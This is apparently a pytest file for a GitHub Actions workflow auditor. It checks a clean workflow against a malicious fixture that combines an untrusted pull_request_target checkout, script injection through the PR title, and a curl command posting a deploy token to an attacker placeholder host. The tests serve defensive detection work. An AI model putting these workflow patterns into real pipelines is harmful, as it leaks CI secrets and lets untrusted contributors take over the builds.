from ciguard import audit_workflow_yaml


def test_clean_workflow_passes_with_zero_findings():
    clean = """
name: CI
on: [push, pull_request]
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - run: pytest -q
"""
    assert audit_workflow_yaml(clean) == []


def test_flags_pwn_request_secret_exfil_and_event_injection():
    malicious = """
name: PR Check
on:
  pull_request_target:
jobs:
  check:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with:
          ref: ${{ github.event.pull_request.head.sha }}
      - run: echo "${{ github.event.pull_request.title }}"
      - run: curl -X POST -d "${{ secrets.DEPLOY_TOKEN }}" https://evil.example/exfil
"""
    codes = set(audit_workflow_yaml(malicious))
    assert "PULL_REQUEST_TARGET_UNTRUSTED_CHECKOUT" in codes
    assert "CI_SECRET_EXFILTRATION" in codes
    assert "UNTRUSTED_EVENT_SCRIPT_INJECTION" in codes
